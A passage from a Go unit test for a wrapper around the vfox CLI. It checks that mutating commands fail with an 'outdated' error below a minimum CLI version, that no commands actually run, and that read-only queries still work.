		cli.SetConfig("proxy.enable", "true"),
		cli.UnsetConfig("proxy.enable"),
	}
	_, err := cli.Start(vfox.VfoxCommand{Arguments: []string{"remove", "--yes", "x"}}, nil)
	checks = append(checks, err)
	_, err = cli.DoctorReport("", "")
	checks = append(checks, err)
	_, err = cli.Aliases("")
	checks = append(checks, err)
	_, err = cli.VersionDetail("nodejs", "")
	checks = append(checks, err)
	for i, err := range checks {
		if !errors.As(err, &outdated) || outdated.Version != "1.0.13" {
			t.Errorf("check %d: %v", i, err)
		}
	}
	if calls := runner.Invocations(); len(calls) != 0 {
		t.Errorf("calls %v", calls)
	}
	if _, err := cli.ConfigEntries(); errors.As(err, &outdated) {
		t.Errorf("a query: %v", err)
	}
	cli.SetVersion("1.1.0")
	if err := cli.SetConfig("proxy.enable", "true"); !errors.As(err, &outdated) {
		t.Errorf("below the minimum: %v", err)
	}
	cli.SetVersion("1.1.1")
	if err := cli.SetConfig("proxy.enable", "true"); errors.As(err, &outdated) {
		t.Errorf("the minimum: %v", err)
	}
}
